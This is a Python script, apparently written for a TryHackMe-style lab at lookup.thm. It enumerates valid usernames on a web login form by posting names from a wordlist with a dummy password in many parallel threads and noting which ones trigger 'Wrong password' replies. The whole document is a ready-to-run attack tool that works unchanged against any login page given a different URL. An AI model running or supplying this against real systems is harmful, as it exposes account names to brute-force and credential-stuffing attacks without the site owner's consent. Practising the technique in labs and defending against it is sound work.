#!/usr/bin/env python3
import argparse
import sys
from concurrent.futures import ThreadPoolExecutor, as_completed
import requests
from requests.adapters import HTTPAdapter
from urllib3.util.retry import Retry

DEFAULT_WORDLIST = "/usr/share/wordlists/seclists/Usernames/Names/names.txt"

def iter_usernames(path):
    with open(path, "r", encoding="utf-8", errors="ignore") as f:
        for line in f:
            u = line.strip()
            if u:
                yield u

def make_session(timeout=10):
    s = requests.Session()
    retry = Retry(
        total=3,
        backoff_factor=0.3,
        status_forcelist=(429, 500, 502, 503, 504),
        allowed_methods=["POST", "GET", "HEAD", "OPTIONS"]
    )
    adapter = HTTPAdapter(max_retries=retry, pool_connections=100, pool_maxsize=100)
    s.mount("http://", adapter)
    s.mount("https://", adapter)
    s.headers.update({"User-Agent": "Mozilla/5.0"})
    s.request_timeout = timeout  # store for easy access
    return s

def check_user(session: requests.Session, target: str, username: str, probe_password="password"):
    """
    Return username if server says 'Wrong password' (i.e., valid user), else None.
    Adjust the marker strings to match the app responses.
    """
    data = {"username": username, "password": probe_password}
    try:
        r = session.post(target, data=data, timeout=session.request_timeout, allow_redirects=True)
        text = r.text or ""
        # Markers you may want to tweak for this specific lab:
        if "Wrong password" in text or "Invalid password" in text:
            return username
        # If app says username invalid explicitly, treat as miss:
        if "Invalid username" in text or "User does not exist" in text:
            return None
        # Heuristic: sometimes 302 to same page on valid user; uncomment if needed
        # if r.status_code in (301, 302) and "login" in r.headers.get("Location","").lower():
        #     return username
    except requests.RequestException:
        # Silently ignore network hiccups; could log if desired
        return None
    return None

def main():
    ap = argparse.ArgumentParser(description="Username validity checker via response message heuristic")
    ap.add_argument("-u", "--url", default="http://lookup.thm/login.php", help="Target login URL")
    ap.add_argument("-w", "--wordlist", default=DEFAULT_WORDLIST, help="Username wordlist path")
    ap.add_argument("-t", "--threads", type=int, default=20, help="Concurrent threads")
    ap.add_argument("--timeout", type=float, default=10, help="Request timeout (seconds)")
    args = ap.parse_args()

    try:
        usernames = list(dict.fromkeys(iter_usernames(args.wordlist)))  # de-dup while preserving order
    except FileNotFoundError:
        print(f"Error: File path {args.wordlist} does not exist.", file=sys.stderr)
        sys.exit(1)

    if not usernames:
        print("No usernames loaded.", file=sys.stderr)
        sys.exit(1)

    session = make_session(timeout=args.timeout)

    print(f"[+] Target: {args.url}")
    print(f"[+] Candidates: {len(usernames)}")
    print(f"[+] Threads: {args.threads}")

    hits = []
    with ThreadPoolExecutor(max_workers=args.threads) as exe:
        futures = {exe.submit(check_user, session, args.url, u): u for u in usernames}
        for fut in as_completed(futures):
            res = fut.result()
            if res:
                hits.append(res)
                print(f"User found: {res}")

    if hits:
        print("\n[+] Likely valid usernames:")
        for u in hits:
            print(u)
    else:
        print("\n[-] No valid usernames detected with current markers.")

if __name__ == "__main__":
    main()
